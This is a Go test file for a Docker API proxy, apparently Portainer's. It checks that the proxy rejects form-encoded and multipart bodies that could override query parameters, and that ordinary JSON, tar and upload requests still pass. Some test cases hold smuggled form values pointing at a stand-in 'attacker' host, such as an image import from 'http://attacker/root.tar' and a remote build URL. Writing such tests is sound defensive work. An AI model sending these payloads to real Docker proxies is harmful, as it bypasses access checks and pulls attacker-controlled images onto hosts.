package docker

import (
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/stretchr/testify/require"
)

// Docker lets a form body override the query, which is all Portainer checks.
func TestProxyRejectsFormBodies(t *testing.T) {
	const form = "application/x-www-form-urlencoded"
	for name, test := range map[string]struct {
		method, path, contentType, body string
		chunked                         bool
	}{
		"image import behind a pull": {method: http.MethodPost, path: "/v1.51/images/create?fromImage=nginx", contentType: form, body: "fromImage=&fromSrc=http://attacker/root.tar"},
		"stop signal":                {method: http.MethodPost, path: "/containers/abc/stop", contentType: form, body: "signal=SIGUSR1"},
		"chunked":                    {method: http.MethodPost, path: "/images/create", contentType: form, body: "fromSrc=-", chunked: true},
		"bad parameter":              {method: http.MethodPost, path: "/images/create", contentType: form + `; a="`, body: "fromSrc=-"},
		"upper case":                 {method: http.MethodPut, path: "/containers/abc/archive", contentType: "Application/X-WWW-Form-Urlencoded", body: "path=/"},
		"multipart":                  {method: http.MethodPost, path: "/images/create", contentType: "multipart/form-data; boundary=x", body: "--x--"},
		"form build":                 {method: http.MethodPost, path: "/build", contentType: form, body: "remote=http://attacker"},
	} {
		t.Run(name, func(t *testing.T) {
			r := httptest.NewRequest(test.method, test.path, strings.NewReader(test.body))
			r.Header.Set("Content-Type", test.contentType)
			if test.chunked {
				r.ContentLength = -1
			}

			// The transport has no daemon: reaching it would panic.
			response, err := (&Transport{}).ProxyDockerRequest(r)
			require.NoError(t, err)
			require.Equal(t, http.StatusBadRequest, response.StatusCode)
			require.NoError(t, response.Body.Close())
		})
	}
}

func TestRejectFormBodyKeepsSupportedRequests(t *testing.T) {
	for name, test := range map[string]struct {
		path, contentType, body string
	}{
		"json":            {"/containers/create", "application/json", `{"Image":"nginx"}`},
		"archive":         {"/containers/abc/archive", "application/x-tar", "tar"},
		"no content type": {"/images/load", "", "tar"},
		"build upload":    {"/build", "multipart/form-data; boundary=x", "--x--"},
		"volume upload":   {"/v2/browse/put", "multipart/form-data; boundary=x", "--x--"},
		"host upload":     {"/browse/put", "multipart/form-data; boundary=x", "--x--"},
		"empty form":      {"/containers/abc/stop", "application/x-www-form-urlencoded", ""},
		"empty multipart": {"/containers/abc/stop", "multipart/form-data; boundary=x", ""},
	} {
		t.Run(name, func(t *testing.T) {
			r := httptest.NewRequest(http.MethodPost, test.path, strings.NewReader(test.body))
			r.Header.Set("Content-Type", test.contentType)

			response, err := rejectFormBody(r, test.path) //nolint:bodyclose // there is no response
			require.NoError(t, err)
			require.Nil(t, response)

			// Nothing was taken from the body on the way through.
			body, err := io.ReadAll(r.Body)
			require.NoError(t, err)
			require.Equal(t, test.body, string(body))
		})
	}
}
